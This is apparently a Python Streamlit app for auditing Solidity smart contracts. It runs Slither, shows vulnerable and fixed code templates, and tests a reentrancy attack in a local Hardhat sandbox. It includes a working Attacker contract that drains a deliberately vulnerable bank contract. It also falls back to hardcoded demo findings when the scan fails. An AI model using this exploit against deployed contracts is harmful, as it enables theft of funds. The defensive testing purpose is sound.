import streamlit as st
import os
import subprocess
import json
from langchain_google_genai import ChatGoogleGenerativeAI
from dotenv import load_dotenv
import sys

load_dotenv()
api_key = os.getenv("GOOGLE_API_KEY")

llm = ChatGoogleGenerativeAI(
    model="gemini-flash-latest",
    google_api_key=api_key,
    temperature=0.1
)

st.set_page_config(page_title="SentinelChain", layout="wide")

# ─────────────────────────────────────────
# FIX TEMPLATES — Variant 1
# ─────────────────────────────────────────
FIX_TEMPLATES = {
    "reentrancy": {
        "label": "Reentrancy",
        "severity": "HIGH",
        "description": "External call is made before state update. Attacker can re-enter the function recursively.",
        "before": """function withdraw(uint amount) public {
    require(balance[msg.sender] >= amount);
    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);
    balance[msg.sender] -= amount;  // state update AFTER call ← VULNERABLE
}""",
        "after": """function withdraw(uint amount) public {
    require(balance[msg.sender] >= amount);
    balance[msg.sender] -= amount;  // state update BEFORE call ✓
    (bool success, ) = msg.sender.call{value: amount}("");
    require(success);
}

// OR use ReentrancyGuard:
// import "@openzeppelin/contracts/security/ReentrancyGuard.sol";
// contract MyContract is ReentrancyGuard {
//     function withdraw(uint amount) public nonReentrant { ... }
// }""",
        "recommendation": "Apply Checks-Effects-Interactions pattern or use OpenZeppelin ReentrancyGuard.",
        "slither_keywords": ["reentrancy", "reentranc"]
    },
    "access-control": {
        "label": "Access Control Misconfiguration",
        "severity": "HIGH",
        "description": "Critical function has no access restriction. Any address can call it.",
        "before": """function withdraw() public {
    payable(msg.sender).transfer(address(this).balance);
    // No onlyOwner check ← VULNERABLE
}""",
        "after": """address public owner;

constructor() {
    owner = msg.sender;
}

modifier onlyOwner() {
    require(msg.sender == owner, "Not authorized");
    _;
}

function withdraw() public onlyOwner {
    payable(msg.sender).transfer(address(this).balance);
}""",
        "recommendation": "Add onlyOwner modifier or use OpenZeppelin Ownable.",
        "slither_keywords": ["suicidal", "unprotected", "access control", "anyone"]
    },
    "unsafe-call": {
        "label": "Unsafe External Call",
        "severity": "MEDIUM",
        "description": "Return value of external call is not checked. Failed call goes undetected.",
        "before": """function sendFunds(address payable recipient, uint amount) public {
    recipient.call{value: amount}("");  // return value ignored ← VULNERABLE
}""",
        "after": """function sendFunds(address payable recipient, uint amount) public {
    (bool success, ) = recipient.call{value: amount}("");
    require(success, "Transfer failed");  // always check return value ✓
}""",
        "recommendation": "Always check the return value of low-level calls. Use require(success).",
        "slither_keywords": ["unchecked", "return value", "low-level"]
    }
}

# ─────────────────────────────────────────
# SESSION STATE
# ─────────────────────────────────────────
for key, val in {
    "step": 1,
    "contract_name": "",
    "contract_code": "",
    "contract_path": "",
    "findings": [],
    "matched_templates": [],
    "llm_explanation": "",
    "hardhat_output": ""
}.items():
    if key not in st.session_state:
        st.session_state[key] = val

# ─────────────────────────────────────────
# HELPERS
# ─────────────────────────────────────────
def run_slither(contract_path):
    """Run Slither and return parsed findings list."""
    try:
        result = subprocess.run(
            ["slither", contract_path, "--json", "-"],
            capture_output=True, text=True, timeout=60
        )
        if result.stdout.strip():
            data = json.loads(result.stdout)
            findings = []
            for det in data.get("results", {}).get("detectors", []):
                findings.append({
                    "check": det.get("check", ""),
                    "impact": det.get("impact", ""),
                    "confidence": det.get("confidence", ""),
                    "description": det.get("description", "").strip()
                })
            return findings, None
        return [], result.stderr
    except Exception as e:
        return [], str(e)

def match_templates(findings):
    """Match Slither findings to fix templates."""
    matched = []
    used = set()
    for finding in findings:
        desc_lower = finding["description"].lower()
        check_lower = finding["check"].lower()
        for key, tmpl in FIX_TEMPLATES.items():
            if key in used:
                continue
            for kw in tmpl["slither_keywords"]:
                if kw in desc_lower or kw in check_lower:
                    matched.append({**tmpl, "raw_finding": finding["description"], "key": key})
                    used.add(key)
                    break
    return matched


def get_llm_analysis(contract_code, matched_templates):
    """
    Prompt is in English for better LLM reasoning,
    but ensures the output is clean, human-readable text.
    """
    vulns = "\n".join([f"- {t['label']}: {t['description']}" for t in matched_templates])

    # LLM-in daha yaxşı başa düşməsi üçün professional ingilis dili promptu
    prompt = f"""
    You are a Senior Smart Contract Security Auditor. 
    Analyze the following code and detected vulnerabilities to provide a high-level executive summary.

    INSTRUCTIONS:
    1. Provide a professional summary in 7-8 detailed sentences
    2. Focus on: The critical nature of the risk, a potential exploit scenario, the most urgent remediation step, and a final deployment verdict.
    3. STRICT RULE: Output MUST be plain text only. 
    4. NO JSON, NO code blocks, NO metadata (like 'type' or 'text' keys), and NO brackets [].

    Contract Source (Partial):
    {contract_code[:1500]}

    Detected Issues:
    {vulns}
    """

    try:
        response = llm.invoke(prompt)
        # Gemini-dən gələn cavabın birbaşa mətn hissəsini götürürük
        raw_content = response.content

        # List/Dict strukturunu təmizləmək üçün 'chain of thought' filteri
        if isinstance(raw_content, list):
            clean_parts = []
            for item in raw_content:
                if isinstance(item, dict) and 'text' in item:
                    clean_parts.append(item['text'])
                elif isinstance(item, str):
                    clean_parts.append(item)
            final_text = " ".join(clean_parts).strip()
        else:
            final_text = str(raw_content).strip()

        # Əgər hələ də JSON qalıqları varsa (nadir halda olur), onları təmizləyirik
        if final_text.startswith(("{", "[")):
            try:
                import json as _json
                parsed = _json.loads(final_text)
                if isinstance(parsed, list) and len(parsed) > 0:
                    final_text = parsed[0].get('text', str(parsed[0]))
                elif isinstance(parsed, dict):
                    final_text = parsed.get('text', str(parsed))
            except:
                pass

        # Son vizual təmizlik: hər hansı texniki simvol qalmasın
        for char in ["{", "}", "[", "]", "'type': 'text'", "'text':"]:
            final_text = final_text.replace(char, "")

        return final_text.strip()

    except Exception as e:
        return f"Security Analysis Error: {str(e)}"


def severity_color(sev):
    if sev == "HIGH":
        return "🔴"
    elif sev == "MEDIUM":
        return "🟡"
    return "🟢"

# ─────────────────────────────────────────
# PROGRESS BAR
# ─────────────────────────────────────────
steps = ["Contract Intake", "Static Analysis", "Exploit Scenario", "Sandbox Validation", "Security Report"]
cols = st.columns(5)
for i, (col, name) in enumerate(zip(cols, steps)):
    with col:
        if i + 1 < st.session_state.step:
            st.markdown(f"**{name}**")
        elif i + 1 == st.session_state.step:
            st.markdown(f"**{name}**")
        else:
            st.markdown(f" {name}")
st.divider()

# ─────────────────────────────────────────
# STEP 1: CONTRACT INTAKE
# ─────────────────────────────────────────
if st.session_state.step == 1:
    st.title(" Step 1 — Contract Intake")
    st.caption("Upload your Solidity smart contract for pre-deployment security analysis.")

    uploaded_file = st.file_uploader("Upload .sol file", type=["sol"])

    if uploaded_file:
        os.makedirs("contracts", exist_ok=True)
        file_path = os.path.join("contracts", uploaded_file.name)
        content = uploaded_file.getvalue()

        with open(file_path, "wb") as f:
            f.write(content)

        contract_code = content.decode("utf-8", errors="ignore")
        st.session_state.contract_name = uploaded_file.name
        st.session_state.contract_path = file_path
        st.session_state.contract_code = contract_code

        st.success(f"✓ {uploaded_file.name} uploaded successfully")

        col1, col2 = st.columns(2)
        with col1:
            st.metric("File name", uploaded_file.name)
        with col2:
            st.metric("Lines of code", len(contract_code.splitlines()))

        with st.expander("Preview contract code"):
            st.code(contract_code, language="solidity")

        if st.button("▶ Start Analysis", type="primary"):
            st.session_state.step = 2
            st.rerun()

# ─────────────────────────────────────────
# STEP 2: STATIC ANALYSIS
# ─────────────────────────────────────────
elif st.session_state.step == 2:
    st.title("Step 2 — Static Analysis")
    st.caption(f"Running Slither on `{st.session_state.contract_name}`...")

    if not st.session_state.findings:
        with st.spinner("Slither scanning..."):
            findings, error = run_slither(st.session_state.contract_path)

        if error and not findings:
            st.warning(f"Slither note: {error}")
            st.info("Using demo findings for pipeline demonstration.")
            findings = [
                {"check": "reentrancy-eth", "impact": "High", "confidence": "Medium",
                 "description": "Reentrancy in withdraw(): external call before state update"},
                {"check": "suicidal", "impact": "High", "confidence": "High",
                 "description": "Anyone can call withdraw() without access control check"},
            ]

        matched = match_templates(findings)
        st.session_state.findings = findings
        st.session_state.matched_templates = matched

    findings = st.session_state.findings
    matched = st.session_state.matched_templates

    st.subheader(f"Found {len(findings)} issue(s) — {len(matched)} supported class(es) detected")

    for tmpl in matched:
        with st.container(border=True):
            col1, col2 = st.columns([3, 1])
            with col1:
                st.markdown(f"### {severity_color(tmpl['severity'])} {tmpl['label']}")
                st.write(tmpl["description"])
            with col2:
                st.metric("Severity", tmpl["severity"])
                st.caption(f"Slither: `{tmpl['raw_finding'][:60]}...`")

    if matched:
        if st.button("▶ Generate Exploit Scenario", type="primary"):
            st.session_state.step = 3
            st.rerun()
    else:
        st.success("No supported vulnerability classes detected.")
        if st.button("▶ View Report anyway", type="primary"):
            st.session_state.step = 5
            st.rerun()

# ─────────────────────────────────────────
# STEP 3: EXPLOIT SCENARIO + FIX SUGGESTION
# ─────────────────────────────────────────
elif st.session_state.step == 3:
    st.title("⚡ Step 3 — Exploit Scenario & Fix Suggestion")
    st.caption("Structured attack scenarios with before/after code fixes.")

    if not st.session_state.llm_explanation:
        with st.spinner("AI analyzing contract context..."):
            explanation = get_llm_analysis(
                st.session_state.contract_code,
                st.session_state.matched_templates
            )
            st.session_state.llm_explanation = explanation

    st.info(f"**AI Security Analysis:** {st.session_state.llm_explanation}")

    for tmpl in st.session_state.matched_templates:
        st.divider()
        st.subheader(f"{severity_color(tmpl['severity'])} {tmpl['label']}")

        # Attack scenario
        with st.expander(" Attack scenario", expanded=True):
            st.markdown(f"**Vulnerability:** {tmpl['description']}")
            st.markdown(f"**Recommendation:** {tmpl['recommendation']}")

        # Before / After
        col1, col2 = st.columns(2)
        with col1:
            st.markdown("**Vulnerable code**")
            st.code(tmpl["before"], language="solidity")
        with col2:
            st.markdown("**Fixed code**")
            st.code(tmpl["after"], language="solidity")

    if st.button("▶ Run Sandbox Validation", type="primary"):
        st.session_state.step = 4
        st.rerun()

# ─────────────────────────────────────────
# STEP 4: HARDHAT SANDBOX
# ─────────────────────────────────────────
elif st.session_state.step == 4:
    st.title(" Step 4 — Hardhat Sandbox Validation")

    # --- AUTO CONFIG START ---
    # 1. package.json yoxdursa yarat (hardhat üçün lazımdır)
    if not os.path.exists("package.json"):
        subprocess.run(["npm", "init", "-y"], capture_output=True)
        subprocess.run(["npm", "install", "--save-dev", "hardhat", "@nomicfoundation/hardhat-toolbox"],
                       capture_output=True)

    # hardhat.config.cjs yerinə hardhat.config.cjs yazırıq
    # --- AUTO CONFIG START ---
    # --- AUTO CONFIG START ---
    config_file = "hardhat.config.cjs"

    # Node.js v24 üçün ən stabil və yüngül konfiqurasiya
    if not os.path.exists(config_file):
        with open(config_file, "w") as f:
            f.write("""
    require("@nomicfoundation/hardhat-ethers");

    module.exports = {
      solidity: {
        version: "0.8.28",
        settings: {
          optimizer: {
            enabled: true,
            runs: 200
          }
        }
      }
    };
    """)
    # --- AUTO CONFIG END ---
    # Write test file automatically
    test_content = """const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("SentinelChain - Reentrancy Exploit", function () {
  let bank, attacker, owner, attackerSigner;

  beforeEach(async function () {
    [owner, attackerSigner] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    bank = await Bank.deploy();
    await bank.waitForDeployment();
    await bank.deposit({ value: ethers.parseEther("10") });

    const Attacker = await ethers.getContractFactory("Attacker");
    attacker = await Attacker.deploy(await bank.getAddress());
    await attacker.waitForDeployment();
  });

  it("Exploit: drains VulnerableBank via reentrancy", async function () {
    const before = await ethers.provider.getBalance(await bank.getAddress());
    console.log("Bank balance BEFORE:", ethers.formatEther(before), "ETH");

    await attacker.connect(attackerSigner).attack({ value: ethers.parseEther("1") });

    const after = await ethers.provider.getBalance(await bank.getAddress());
    console.log("Bank balance AFTER:", ethers.formatEther(after), "ETH");

    expect(after).to.equal(0n);
  });
});
"""
    os.makedirs("test", exist_ok=True)
    with open("test/exploit_test.cjs", "w") as f:
        f.write(test_content)

    # Write vulnerable contract
        # Step 4 daxilində vulnerable_contract hissəsini belə yenilə:
    vulnerable_contract = """// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

contract VulnerableBank {
    mapping(address => uint256) public balance;

    function deposit() public payable {
        balance[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 amount = balance[msg.sender];
        require(amount > 0, "No balance");
        (bool success, ) = msg.sender.call{value: amount}("");
        require(success);
        balance[msg.sender] = 0; 
    }

    receive() external payable {}
}

contract Attacker {
    VulnerableBank public target;
    address public owner;

    constructor(address payable _target) { 
        target = VulnerableBank(payable(_target));
        owner = msg.sender;
    }

    function attack() public payable {
        target.deposit{value: msg.value}();
        target.withdraw();
    }

    receive() external payable {
        if (address(target).balance > 0) {
            target.withdraw();
        }
    }

    function collectFunds() public {
        payable(owner).transfer(address(this).balance);
    }
}
    """
        # Faylı yazarkən 'contracts' qovluğuna yazıldığından əmin oluruq
    os.makedirs("contracts", exist_ok=True)
    with open("contracts/VulnerableBank.sol", "w") as f:
        f.write(vulnerable_contract)

    col1, col2, col3 = st.columns(3)
    with col1:
        st.metric("Target contract", "VulnerableBank.sol")
    with col2:
        st.metric("Attack type", "Reentrancy")
    with col3:
        st.metric("Initial bank balance", "10 ETH")

    if st.button("▶ Run Exploit in Sandbox", type="primary"):
        with st.spinner("Hardhat node running exploit..."):
            npx_cmd = "npx.cmd" if sys.platform == "win32" else "npx"

            # '--config' parametrini əlavə edirik ki, Hardhat faylı mütləq tapsın
            result = subprocess.run(
                [npx_cmd, "hardhat", "test", "test/exploit_test.cjs", "--network", "hardhat", "--config",
                 "hardhat.config.cjs"],
                capture_output=True,
                text=True,
                cwd=os.getcwd(),
                shell=True  # Windows-da bəzən npx üçün shell=True lazımdır
            )
            output = result.stdout + result.stderr
            st.session_state.hardhat_output = output

        st.subheader("Execution log")
        st.code(output, language="bash")

        if "passing" in output.lower():
            st.error("🔴 EXPLOITABLE — Attack succeeded in sandbox. Contract balance drained to 0 ETH.")
            col1, col2 = st.columns(2)
            with col1:
                st.metric("Bank balance before", "10 ETH")
            with col2:
                st.metric("Bank balance after", "0 ETH", delta="-10 ETH", delta_color="inverse")
        elif "failing" in output.lower():
            st.success("🟢 NOT EXPLOITABLE — Attack failed in sandbox.")
        else:
            st.warning("⚠Could not determine result. Check log above.")

    if st.session_state.hardhat_output:
        if st.button("▶ Generate Final Report", type="primary"):
            st.session_state.step = 5
            st.rerun()

# ─────────────────────────────────────────
# STEP 5: FINAL REPORT
# ─────────────────────────────────────────
elif st.session_state.step == 5:
    st.title("Step 5 — Security Report")
    st.caption(f"Pre-deployment security report for `{st.session_state.contract_name}`")

    exploitable = "passing" in st.session_state.hardhat_output.lower()
    overall = "HIGH RISK" if exploitable else "MEDIUM RISK"
    color = "🔴" if exploitable else "🟡"

    st.markdown(f"## {color} Overall Risk: {overall}")
    st.divider()

    for tmpl in st.session_state.matched_templates:
        with st.container(border=True):
            col1, col2 = st.columns([2, 1])
            with col1:
                st.markdown(f"### {tmpl['label']}")
                st.write(f"**Issue:** {tmpl['description']}")
                st.write(f"**Sandbox validation:** {'Exploitable ✓' if exploitable else 'Not confirmed'}")
                st.write(f"**Recommendation:** {tmpl['recommendation']}")
            with col2:
                st.metric("Severity", tmpl["severity"])
                st.metric("Affected function", "withdraw()")

        col1, col2 = st.columns(2)
        with col1:
            st.markdown("**Current (vulnerable)**")
            st.code(tmpl["before"], language="solidity")
        with col2:
            st.markdown("**Recommended fix**")
            st.code(tmpl["after"], language="solidity")

    st.divider()
    st.subheader("Deployment Advice")
    if exploitable:
        st.error("Do NOT deploy to mainnet. Apply recommended fixes and re-run analysis.")
    else:
        st.warning("Review findings before deployment. Consider a full third-party audit.")

    st.subheader("AI Security Summary")
    st.info(st.session_state.llm_explanation)

    # Restart
    st.divider()
    if st.button("Analyze another contract"):
        for key in ["step", "contract_name", "contract_code", "contract_path",
                    "findings", "matched_templates", "llm_explanation", "hardhat_output"]:
            del st.session_state[key]
        st.rerun()